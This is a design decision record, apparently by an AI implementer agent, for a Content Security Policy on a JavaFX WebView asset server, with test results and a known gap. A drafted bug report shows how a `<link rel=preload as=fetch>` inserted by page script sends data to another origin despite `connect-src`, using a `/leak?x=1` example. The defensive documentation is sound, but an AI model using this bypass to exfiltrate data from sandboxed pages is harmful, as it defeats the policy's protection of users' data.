# Content Security Policy on every asset server response

**Decision:** every response from the asset server (HTML, scripts, errors) carries:

```
default-src 'none'; script-src 'self'; style-src 'self' 'unsafe-inline'; connect-src 'self';
img-src 'self' data: blob:; font-src 'self' data:; media-src 'self' data: blob:; worker-src 'self' blob:;
manifest-src 'self'; frame-src 'self'; child-src 'self'; frame-ancestors 'self'; form-action 'self';
base-uri 'self'; object-src 'none'
```

- Scripts, fetch/XHR, frames, workers and form posts: the asset origin only.
- **No inline or eval'd script.** The ticket allows only the inline script the runtime injects, and it injects none: the bridge goes in through `WebEngine.executeScript`, which CSP doesn't apply to (tested: injection, `takxready` and `emit` all work under this policy). So no hash or nonce.
- **Inline styles are allowed** (`'unsafe-inline'` in `style-src` only). React `style` attributes set through markup, and CSS-in-JS libraries (emotion/MUI, styled-components), insert inline styles. Inline styles can't load anything: images, fonts and fetches still need the asset origin or `data:`/`blob:`.
- `data:` and `blob:` are allowed for images, fonts and media, because Vite inlines small assets as `data:` URLs.
- **`blob:` workers are allowed** (`worker-src 'self' blob:`), for Vite's `?worker&inline` and libraries that build workers from blobs (maplibre-gl, comlink-style inline workers). This doesn't widen the origin restriction: a blob is made by the page's own script, and the worker inherits this policy. Tested: a blob worker's `fetch` and `importScripts` to another origin are refused, with 0 requests sent (`HardeningFxTest.blobWorkersRunButStayOnTheOrigin`). The trade-off: a blob worker runs code built from a string, which `script-src` (no `'unsafe-eval'`) refuses on the page itself. That code still can't reach another origin.
- Sent on every response rather than only HTML, so nothing served (a worker script, an error page) is ever without it.

**Context:** #7 ("CSP on every HTML response ... check that a stock Vite + React build still runs under it").

**Options considered:**
- `style-src 'self'` (no inline styles). Stricter, but breaks common React component libraries. CSS injection risk is limited by the other directives.
- Remote images allowed (`img-src *`), e.g. for map tiles. Rejected: an image URL is an easy way to send data out. A plugin that needs remote content should get it through its Java bridge.
- A `<meta>` CSP written into `index.html` at build time. Rejected: the server header can't be left out by a plugin's build and covers every response.

**Consequences:**
- **Known gap: `<link rel="preload" as="fetch" href="<other origin>">` is not blocked.** OpenJFX 21.0.5's WebKit doesn't apply `connect-src` to fetch-type preloads. The request goes out, with no console refusal, and the navigation lock isn't asked because it's a subresource. Every other `as=` value (image, script, style, font, track, worker), `prefetch` and `modulepreload` are refused. It's an exfiltration channel (data in the URL) for script already running in the bundle, for example a compromised dependency. It doesn't let other pages read the bundle (that's the token), and the page can't receive the response (no CORS read without `connect-src`). There is no fix in the runtime:
  - JavaFX has no per-WebView network hook. `NetworkContext.fwkLoad` hands the request straight to `URLLoader`/`java.net.URL`, and the only interception points (`URLStreamHandlerFactory`, `ProxySelector`) are JVM-wide and would affect all of TAKX.
  - Removing the `<link>` doesn't help: the request starts when the element is inserted, even if it is removed in the same task (tested).
  - `HardeningFxTest.knownGapFetchPreloadReachesAnotherOrigin` pins this behaviour, so an OpenJFX upgrade that fixes it makes the test fail (then flip it to "blocked" and remove this entry).
  - Draft upstream report for the owner to post (bugreport.java.com / openjdk/jfx). Not filed by the loop:

    > **Title:** WebView: `<link rel=preload as=fetch>` ignores Content-Security-Policy `connect-src`
    >
    > **Component:** javafx/web. **Version:** OpenJFX 21.0.5 (Linux x64; JDK 17.0.17). Not yet checked on a current jfx build.
    >
    > **Description:** A page served with `Content-Security-Policy: default-src 'none'; script-src 'self'; connect-src 'self'` can still make WebView send a GET to any origin by inserting `<link rel="preload" as="fetch" crossorigin href="http://other.example/x?data">`. `fetch()` and `XMLHttpRequest` to the same URL are refused with "Refused to connect ... connect-src", and preloads with other `as` values are refused by their directives. The fetch preload is sent with no console message. In WebKit the preload's destination is "fetch", which maps to `connect-src`, so it should be refused.
    >
    > **Steps:** (1) Serve `index.html` with the header above and a same-origin module script that runs `document.head.insertAdjacentHTML('beforeend', '<link rel=preload as=fetch crossorigin href="http://127.0.0.1:<port2>/leak?x=1">')`. (2) Load it in a `WebView`. (3) Watch a server on `<port2>`.
    >
    > **Expected:** no request to `<port2>`; console "Refused to load ... connect-src". **Actual:** `GET /leak?x=1` reaches `<port2>`; no console message.
    >
    > **Workaround:** none at the application level; JavaFX has no per-WebView request filter.
- **No WebAssembly.** This WebView has no `WebAssembly` object at all, so WASM apps can't run whatever the CSP allows (there is no `'wasm-unsafe-eval'` to decide on).
- Libraries that need `eval`/`new Function` (some template engines, older Ajv) fail in panels. The refusal shows in the TAKX log as a `[console:<plugin>/<panel>] Refused to ...` line, and the page gets a `securitypolicyviolation` event.
- Verified: the stock `npm create vite@6 -- --template react-ts` app (built with `--base ./`) renders, handles a click, and loads its CSS and both images with no refusals (JUnit, real WebView). In TAKX, fetch, XHR and a `<script>` from another origin and a form post to one were refused, and the other origin got no connections.
- The dev server (dev builds only, 7-release-build.md) serves its own pages without this CSP. Vite's dev client needs inline scripts.

**Made by:** implementer agent, #7.
